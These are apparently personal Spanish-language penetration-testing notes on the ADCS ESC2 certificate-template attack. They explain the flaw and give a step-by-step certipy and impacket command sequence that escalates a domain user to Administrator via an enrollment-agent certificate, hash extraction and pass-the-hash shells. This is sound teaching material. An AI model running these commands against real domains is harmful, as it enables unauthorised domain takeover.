# ADCS Attacks 

Tags: #Windows #PrivEsc #ESC #Linux #ADCS #ESC2 

# ESC 2 - Any Purpose / No EKU Template
## ¿Por qué funciona?

* Un certificado con EKU **Any Purpose** sirve para **cualquier uso** → incluye Client Authentication y Certificate Request Agent
* El DC lo acepta en **PKINIT** igual que uno de Client Auth → autenticación como el usuario del certificado
* Como también funciona como **Enrollment Agent**, permite pedir certificados **a nombre de otros usuarios** (camino de ESC3)
* Un template **sin EKU** genera un certificado de **Subordinate CA** → puede firmar certificados nuevos (no sirve directo para auth en el dominio porque esa CA no está en NTAuth)

! Si además tiene `Enrollee Supplies Subject: True` → se explota igual que ESC1
! Si no → usar el certificado como Enrollment Agent contra otro template (ej. `User`, schema v1)

---

El template tiene EKU **Any Purpose** o **ningún EKU**. El certificado emitido puede usarse para cualquier fin, incluido autenticarse en el dominio o pedir certificados en nombre de otros usuarios.

Requisitos (todos deben cumplirse):
* **Enrollment Rights** → un grupo al que pertenecemos
* **Extended Key Usage** → `Any Purpose` (OID `2.5.29.37.0`) o vacío
* **Requires Manager Approval** → `False`
* **Authorized Signatures Required** → `0`
* **Enabled** → `True`

## Enumeración General

```bash
# Sincronizar el reloj con el DC
❯ sudo timedatectl set-ntp off 
❯ sudo ntpdate -u IP_DC
```

```bash 
# Buscar certificados vulnerables 
❯ certipy-ad find -u user@domain.local -p 'P@$$w0rd123!' -dc-ip IP_DC -vulnerable -stdout

Donde se obtiene:
	- CA Name 
	- Template Name  
	- Enrollment Rights -> (Quién puede solicitar el certificado directamente)

# En el comando Find se obtiene algo similar 
NOTA:
	[*] Checking web enrollment for CA 'Orion-CA' @ 'COMET.orion.local'

Donde:
	Certificate Authorities
	    CA Name     : Orion-CA            → -ca
	    DNS Name    : COMET.orion.local   → -target
```

## ESC 2 - Forma1

```bash
Paso 1:
# Solicitar un certificado usando el template con EKU 'Any Purpose' y se obtiene un archivo llamado 'user.pfx'
❯ certipy-ad req -u user@domain.local -p 'P@$$w0rd123!' -ca 'CA_Name' -target DNS_Name -dc-ip IP_DC -template 'Template_Name'
 
Paso 2:
# Solicitar un certificado a nombre de Administrator usando el certificado Any Purpose como agente contra un template de autenticación que permita enrollment on-behalf-of
❯ certipy-ad req -u user@domain.local -p 'P@$$w0rd123!' -dc-ip IP_DC -ca 'CA_Name' -template 'User' -target DNS_Name -on-behalf-of 'Domain(NetBIOS)\Administrator' -pfx user.pfx

	# template = Utilizar una plantilla por defecto (User)
	# on-behalf-of = Significa "en nombre de". Le dice a la CA: "soy un Enrollment Agent y pido este certificado para otro usuario"

NOTA:
	- Se obtiene un archivo llamado 'administrator.pfx'
	- El formato de -on-behalf-of es 'DOMINIO\usuario', con el nombre 'NetBIOS' del dominio (ORION), no el 'FQDN' (orion.local).

Paso 3:
# Autenticarse usando el certificado obteniendo un TGT para obtener el HASH NTLM
❯ certipy-ad auth -pfx administrator.pfx -domain domain.local -dc-ip IP_DC

Paso 4:
# Conectarse al server como Administrator 
❯ impacket-wmiexec -hashes LM:NThash administrator@IP_DC
❯ impacket-psexec administrator@<IP> -hashes :NThash
❯ evil-winrm -i IP_DC -u Administrator -H NThash

NOTA:
	- Si no funciona utilizar 'WMIExec2' para la evasión y conexión mediante WMI
	- Puede que el usuario 'Administrator' no funcione, por lo que se debe de ver en Bloodhound que otros usuarios son admin y emitir el certificado a su nombre. 
```